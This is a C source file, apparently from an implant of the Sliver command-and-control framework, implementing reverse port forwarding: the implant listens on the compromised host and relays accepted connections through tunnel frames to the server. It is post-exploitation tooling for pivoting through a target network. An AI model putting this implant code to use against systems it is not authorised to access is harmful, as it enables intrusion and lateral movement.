/* src/modes/rportfwd.c - reverse port forwarding (rportfwd).
 *
 * The implant listens on BindAddress (target side). A connection accepted there becomes a
 * reverse tunnel: the first TunnelData frame carries CreateReverse=true and
 * Rportfwd{TunnelID, Protocol=TCP, AuthorizationID}; the server dials ForwardAddress and
 * relays bytes both ways through TunnelData frames with the same TunnelID.
 *
 * Ownership mirrors portfwd.c: one module lock guards the listener and connection slots;
 * the accept thread is the only party that closes its listening socket; the connection
 * relay thread is the only party that closes the accepted socket (others only shutdown()).
 */
#include "sliver/rpc.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/proto.h"

#define SLIVER_MAX_RPORTFWD_LISTENERS 16
#define SLIVER_MAX_RPORTFWD_CONNS 64
#define SLIVER_RPORTFWD_CHUNK 8192
#define SLIVER_RPORTFWD_POLL_MS 200
#define SLIVER_RPORTFWD_SEND_TIMEOUT_MS 5000
#define SLIVER_RPORTFWD_ACCEPT_POLL_MS 200

typedef struct {
  int used;
  uint32_t id;
  char bind_address[256];
  char forward_address[256];
  uint32_t forward_port;
  char authorization_id[128];
  int32_t keep_alive;
  sliver_socket_t *ls;
  volatile int stop;
  int closing;
} rportfwd_listener_t;

typedef struct {
  int used;
  uint64_t tunnel_id;
  sliver_socket_t *sock;
  uint64_t sequence;
  uint64_t read_sequence;
  char authorization_id[128];
  char forward_host[256];
  uint32_t forward_port;
  volatile int stop;
} rportfwd_conn_t;

static rportfwd_listener_t g_listeners[SLIVER_MAX_RPORTFWD_LISTENERS];
static rportfwd_conn_t g_conns[SLIVER_MAX_RPORTFWD_CONNS];
static sliver_mutex_t *g_lock = NULL;
static sliver_shell_send_fn g_send = NULL;
static uint32_t g_next_listener_id = 1;
static uint64_t g_next_tunnel = 1;

static void rportfwd_accept_thread(void *arg);
static void rportfwd_conn_thread(void *arg);

static void rp_lock(void) {
  if (g_lock == NULL) {
    g_lock = sliver_mutex_create();
  }
  if (g_lock != NULL) {
    sliver_mutex_lock(g_lock);
  }
}

static void rp_unlock(void) {
  if (g_lock != NULL) {
    sliver_mutex_unlock(g_lock);
  }
}

void sliver_rportfwd_set_sender(sliver_shell_send_fn fn) { g_send = fn; }

/* "host:port" / ":port" / "[::]:port". host may be empty (any interface). */
static int rportfwd_split_address(const char *addr, char *host, size_t host_cap, uint16_t *port) {
  const char *colon;
  const char *h;
  size_t hlen;
  char *end = NULL;
  unsigned long p;

  if (addr == NULL || addr[0] == '\0') {
    return -1;
  }
  if (addr[0] == '[') {
    const char *rb = strchr(addr, ']');
    if (rb == NULL || rb[1] != ':') {
      return -1;
    }
    h = addr + 1;
    hlen = (size_t)(rb - h);
    colon = rb + 1;
  } else {
    colon = strrchr(addr, ':');
    if (colon == NULL) {
      return -1;
    }
    h = addr;
    hlen = (size_t)(colon - h);
  }
  if (hlen >= host_cap) {
    return -1;
  }
  memcpy(host, h, hlen);
  host[hlen] = '\0';
  p = strtoul(colon + 1, &end, 10);
  if (end == colon + 1 || *end != '\0' || p == 0 || p > 65535) {
    return -1;
  }
  *port = (uint16_t)p;
  return 0;
}

/* Requires g_lock. */
static uint64_t rp_alloc_tunnel_id_locked(void) {
  uint64_t v;
  int clash;

  do {
    g_next_tunnel++;
    v = ((uint64_t)sliver_now_ms() << 20) ^ (g_next_tunnel * 0x9e3779b97f4a7c15ULL) ^ 0x52504657ULL;
    if (v == 0) {
      v = g_next_tunnel + 1;
    }
    clash = 0;
    for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_CONNS; ++i) {
      if (g_conns[i].used && g_conns[i].tunnel_id == v) {
        clash = 1;
      }
    }
  } while (clash);
  return v;
}

/* Requires g_lock. */
static rportfwd_conn_t *rp_conn_find_locked(uint64_t tunnel_id) {
  for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_CONNS; ++i) {
    if (g_conns[i].used && g_conns[i].tunnel_id == tunnel_id) {
      return &g_conns[i];
    }
  }
  return NULL;
}

/* socket -> tunnel. `first` is 1 until the CreateReverse frame has been sent. */
static int rp_send_frame(rportfwd_conn_t *c, const void *data, size_t len, int *first) {
  sliver_buf_t msg;
  uint64_t seq;
  uint64_t ack;
  uint64_t tid;
  int rc;

  if (g_send == NULL) {
    return -1;
  }
  sliver_buf_init(&msg);
  rp_lock();
  seq = c->sequence;
  ack = c->read_sequence;
  tid = c->tunnel_id;
  if (*first) {
    sliver_rportfwd_info_t info;
    memset(&info, 0, sizeof(info));
    info.protocol = 1; /* PortFwdProtoTCP */
    info.tunnel_id = tid;
    (void)snprintf(info.authorization_id, sizeof(info.authorization_id), "%s", c->authorization_id);
    if (c->authorization_id[0] == '\0') {
      /* Legacy compatibility: servers without an authorization capability expect Host/Port. */
      (void)snprintf(info.host, sizeof(info.host), "%s", c->forward_host);
      info.port = c->forward_port;
    }
    rc = sliver_tunnel_data_encode_reverse(&msg, data, len, seq, tid, &info);
  } else {
    rc = sliver_tunnel_data_encode(&msg, data, len, 0, seq, tid, ack);
  }
  if (rc == 0) {
    rc = g_send(SLIVER_MSG_TUNNEL_DATA, msg.data, msg.len);
    if (rc == 0) {
      c->sequence++;
      *first = 0;
    }
  }
  rp_unlock();
  sliver_buf_free(&msg);
  return rc;
}

/* Terminal: MsgTunnelClose{Closed, Sequence = exclusive prefix, TunnelID, Rportfwd={}}. */
static void rp_send_terminal(rportfwd_conn_t *c) {
  sliver_buf_t msg;
  uint64_t seq;
  uint64_t tid;

  if (g_send == NULL) {
    return;
  }
  rp_lock();
  seq = c->sequence;
  tid = c->tunnel_id;
  rp_unlock();
  sliver_buf_init(&msg);
  if (sliver_tunnel_close_encode_reverse(&msg, seq, tid) == 0) {
    (void)g_send(SLIVER_MSG_TUNNEL_CLOSE, msg.data, msg.len);
  }
  sliver_buf_free(&msg);
}

static void rportfwd_conn_thread(void *arg) {
  rportfwd_conn_t *c = (rportfwd_conn_t *)arg;
  sliver_socket_t *sock;
  char buf[SLIVER_RPORTFWD_CHUNK];
  int first = 1;

  rp_lock();
  sock = c->sock;
  rp_unlock();

  while (!c->stop && sock != NULL) {
    long n = sliver_socket_recv(sock, buf, sizeof(buf));
    if (n == 0) {
      break;
    }
    if (n < 0) {
      if (n == -2 && !c->stop) {
        continue;
      }
      break;
    }
    if (first) {
      LOG_INFO("rportfwd: tunnel=%llu first frame %ld bytes (create-reverse)",
               (unsigned long long)c->tunnel_id, n);
    }
    if (rp_send_frame(c, buf, (size_t)n, &first) != 0) {
      LOG_WARN("rportfwd: tunnel send failed, closing tunnel=%llu",
               (unsigned long long)c->tunnel_id);
      break;
    }
  }
  rp_send_terminal(c);
  rp_lock();
  if (sock != NULL) {
    sliver_socket_close(sock);
  }
  c->sock = NULL;
  memset(c, 0, sizeof(*c));
  rp_unlock();
}

static void rportfwd_accept_thread(void *arg) {
  rportfwd_listener_t *l = (rportfwd_listener_t *)arg;

  for (;;) {
    sliver_socket_t *s;
    rportfwd_conn_t *c = NULL;
    sliver_thread_t *th;

    rp_lock();
    if (l->stop) {
      rp_unlock();
      break;
    }
    rp_unlock();

    s = sliver_tcp_accept(l->ls, SLIVER_RPORTFWD_ACCEPT_POLL_MS);
    if (s == NULL) {
      continue;
    }
    if (l->keep_alive < 0) {
      sliver_socket_set_keepalive(s, 0, 0);
    } else {
      sliver_socket_set_keepalive(s, 1, l->keep_alive > 0 ? (int)l->keep_alive : 30);
    }
    sliver_socket_set_recv_timeout(s, SLIVER_RPORTFWD_POLL_MS);
    sliver_socket_set_send_timeout(s, SLIVER_RPORTFWD_SEND_TIMEOUT_MS);

    rp_lock();
    for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_CONNS; ++i) {
      if (!g_conns[i].used) {
        c = &g_conns[i];
        break;
      }
    }
    if (c != NULL) {
      memset(c, 0, sizeof(*c));
      c->used = 1;
      c->sock = s;
      c->tunnel_id = rp_alloc_tunnel_id_locked();
      (void)snprintf(c->authorization_id, sizeof(c->authorization_id), "%s", l->authorization_id);
      (void)snprintf(c->forward_host, sizeof(c->forward_host), "%s", l->forward_address);
      c->forward_port = l->forward_port;
      c->sequence = 0;
      c->read_sequence = 0;
      c->stop = 0;
    }
    rp_unlock();
    if (c == NULL) {
      LOG_WARN("rportfwd: no free connection slot");
      sliver_socket_close(s);
      continue;
    }
    th = sliver_thread_create(rportfwd_conn_thread, c);
    if (th == NULL) {
      rp_lock();
      memset(c, 0, sizeof(*c));
      rp_unlock();
      sliver_socket_close(s);
      continue;
    }
    sliver_thread_detach(th);
  }

  rp_lock();
  if (l->ls != NULL) {
    sliver_socket_close(l->ls);
    l->ls = NULL;
  }
  memset(l, 0, sizeof(*l));
  rp_unlock();
}

/* RportFwdStartListenerReq{BindAddress=1,BindPort=2,ForwardPort=3,ForwardAddress=4,KeepAlive=5,
 * AuthorizationID=6} -> RportFwdListener{ID=1,BindAddress=2,BindPort=3,ForwardAddress=4,
 * ForwardPort=5,AuthorizationID=6,Response=9}. */
int sliver_rpc_handle_rportfwd_start(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_rportfwd_start_req_t r;
  char host[256];
  uint16_t port = 0;
  char err[320];
  sliver_socket_t *ls;
  rportfwd_listener_t *slot = NULL;
  uint32_t id = 0;
  int dup = 0;
  sliver_thread_t *th;

  if (!sliver_rpc_has_capability(SLIVER_CAP_TUNNEL)) {
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "",
                                           "reverse port forwarding is not available in beacon mode");
  }
  if (sliver_rportfwd_start_req_decode(req->data, req->data_len, &r) != 0) {
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "",
                                           "invalid RportFwdStartListenerReq");
  }
  rp_lock();
  for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_LISTENERS; ++i) {
    if (g_listeners[i].used && !g_listeners[i].closing &&
        strcmp(g_listeners[i].bind_address, r.bind_address) == 0) {
      dup = 1;
      break;
    }
  }
  rp_unlock();
  if (dup) {
    (void)snprintf(err, sizeof(err), "Already listening on %s\n", r.bind_address);
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "", err);
  }
  if (rportfwd_split_address(r.bind_address, host, sizeof(host), &port) != 0) {
    (void)snprintf(err, sizeof(err), "listen tcp %s: invalid bind address", r.bind_address);
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "", err);
  }
  ls = sliver_tcp_listen(host, port);
  if (ls == NULL) {
    (void)snprintf(err, sizeof(err), "listen tcp %s: bind failed", r.bind_address);
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "", err);
  }
  rp_lock();
  for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_LISTENERS; ++i) {
    if (g_listeners[i].used && !g_listeners[i].closing &&
        strcmp(g_listeners[i].bind_address, r.bind_address) == 0) {
      dup = 1;
      break;
    }
  }
  if (!dup) {
    for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_LISTENERS; ++i) {
      if (!g_listeners[i].used) {
        slot = &g_listeners[i];
        break;
      }
    }
  }
  if (dup || slot == NULL) {
    rp_unlock();
    sliver_socket_close(ls);
    if (dup) {
      (void)snprintf(err, sizeof(err), "Already listening on %s\n", r.bind_address);
    } else {
      (void)snprintf(err, sizeof(err), "rportfwd: no free listener slot");
    }
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "", err);
  }
  memset(slot, 0, sizeof(*slot));
  slot->used = 1;
  slot->id = g_next_listener_id++;
  if (g_next_listener_id == 0) {
    g_next_listener_id = 1;
  }
  id = slot->id;
  (void)snprintf(slot->bind_address, sizeof(slot->bind_address), "%s", r.bind_address);
  (void)snprintf(slot->forward_address, sizeof(slot->forward_address), "%s", r.forward_address);
  slot->forward_port = r.forward_port;
  (void)snprintf(slot->authorization_id, sizeof(slot->authorization_id), "%s", r.authorization_id);
  slot->keep_alive = r.keep_alive;
  slot->ls = ls;
  rp_unlock();

  th = sliver_thread_create(rportfwd_accept_thread, slot);
  if (th == NULL) {
    rp_lock();
    memset(slot, 0, sizeof(*slot));
    rp_unlock();
    sliver_socket_close(ls);
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "",
                                           "rportfwd: cannot start accept thread");
  }
  sliver_thread_detach(th);
  LOG_INFO("rportfwd: listening on %s -> %s (id=%u auth=%s)", r.bind_address,
           r.forward_address, (unsigned)id, r.authorization_id);

  /* Go: BindPort and ForwardPort are both req.ForwardPort. */
  return sliver_rportfwd_listener_encode(out, id, r.bind_address, r.forward_port,
                                         r.forward_address, r.forward_port, r.authorization_id,
                                         NULL);
}

int sliver_rpc_handle_rportfwd_stop(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_rportfwd_stop_req_t r;
  rportfwd_listener_t *l = NULL;
  char bind_address[256] = "";
  char forward_address[256] = "";
  char auth[128] = "";

  if (!sliver_rpc_has_capability(SLIVER_CAP_TUNNEL)) {
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "",
                                           "reverse port forwarding is not available in beacon mode");
  }
  if (sliver_rportfwd_stop_req_decode(req->data, req->data_len, &r) != 0) {
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "",
                                           "invalid RportFwdStopListenerReq");
  }
  rp_lock();
  for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_LISTENERS; ++i) {
    if (g_listeners[i].used && !g_listeners[i].closing && g_listeners[i].id == r.id) {
      l = &g_listeners[i];
      break;
    }
  }
  if (l != NULL) {
    (void)snprintf(bind_address, sizeof(bind_address), "%s", l->bind_address);
    (void)snprintf(forward_address, sizeof(forward_address), "%s", l->forward_address);
    (void)snprintf(auth, sizeof(auth), "%s", l->authorization_id);
    l->closing = 1;
    l->stop = 1;
  }
  rp_unlock();
  if (l == NULL) {
    return sliver_rportfwd_listener_encode(out, 0, "", 0, "", 0, "", "Invalid ID\n");
  }
  LOG_INFO("rportfwd: stop listener id=%u", (unsigned)r.id);
  return sliver_rportfwd_listener_encode(out, r.id, bind_address, 0, forward_address, 0, auth,
                                         NULL);
}

int sliver_rpc_handle_rportfwd_list(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_rportfwd_listener_t list[SLIVER_MAX_RPORTFWD_LISTENERS];
  size_t n = 0;

  (void)req;
  if (!sliver_rpc_has_capability(SLIVER_CAP_TUNNEL)) {
    return sliver_rportfwd_listeners_encode(out, NULL, 0,
                                            "reverse port forwarding is not available in beacon mode");
  }
  rp_lock();
  for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_LISTENERS; ++i) {
    if (g_listeners[i].used && !g_listeners[i].closing) {
      memset(&list[n], 0, sizeof(list[n]));
      list[n].id = g_listeners[i].id;
      (void)snprintf(list[n].bind_address, sizeof(list[n].bind_address), "%s",
                     g_listeners[i].bind_address);
      (void)snprintf(list[n].forward_address, sizeof(list[n].forward_address), "%s",
                     g_listeners[i].forward_address);
      list[n].forward_port = g_listeners[i].forward_port;
      (void)snprintf(list[n].authorization_id, sizeof(list[n].authorization_id), "%s",
                     g_listeners[i].authorization_id);
      ++n;
    }
  }
  rp_unlock();
  return sliver_rportfwd_listeners_encode(out, list, n, NULL);
}

/* Inbound TunnelData for a reverse tunnel: data -> accepted socket. Returns 1 if handled. */
int sliver_rportfwd_tunnel_data(const sliver_tunnel_data_t *td) {
  rportfwd_conn_t *c;

  if (td == NULL) {
    return 0;
  }
  rp_lock();
  c = rp_conn_find_locked(td->tunnel_id);
  if (c == NULL) {
    rp_unlock();
    return 0;
  }
  if (td->resend) {
    /* Reverse tunnels do not use the legacy resend protocol; ignore it. */
    rp_unlock();
    return 1;
  }
  if (td->data_len != 0 && c->sock != NULL) {
    if (sliver_socket_send(c->sock, td->data, td->data_len) < 0) {
      c->stop = 1;
      sliver_socket_shutdown(c->sock);
    }
  }
  if (td->sequence + 1 > c->read_sequence) {
    c->read_sequence = td->sequence + 1;
  }
  if (td->closed) {
    c->stop = 1;
    if (c->sock != NULL) {
      sliver_socket_shutdown(c->sock);
    }
  }
  rp_unlock();
  return 1;
}

int sliver_rportfwd_tunnel_close(uint64_t tunnel_id) {
  rportfwd_conn_t *c;

  rp_lock();
  c = rp_conn_find_locked(tunnel_id);
  if (c == NULL) {
    rp_unlock();
    return 0;
  }
  c->stop = 1;
  if (c->sock != NULL) {
    sliver_socket_shutdown(c->sock);
  }
  rp_unlock();
  return 1;
}

void sliver_rportfwd_shutdown(void) {
  rp_lock();
  for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_LISTENERS; ++i) {
    if (g_listeners[i].used) {
      g_listeners[i].stop = 1;
    }
  }
  for (size_t i = 0; i < SLIVER_MAX_RPORTFWD_CONNS; ++i) {
    if (g_conns[i].used) {
      g_conns[i].stop = 1;
      if (g_conns[i].sock != NULL) {
        sliver_socket_shutdown(g_conns[i].sock);
      }
    }
  }
  rp_unlock();
}
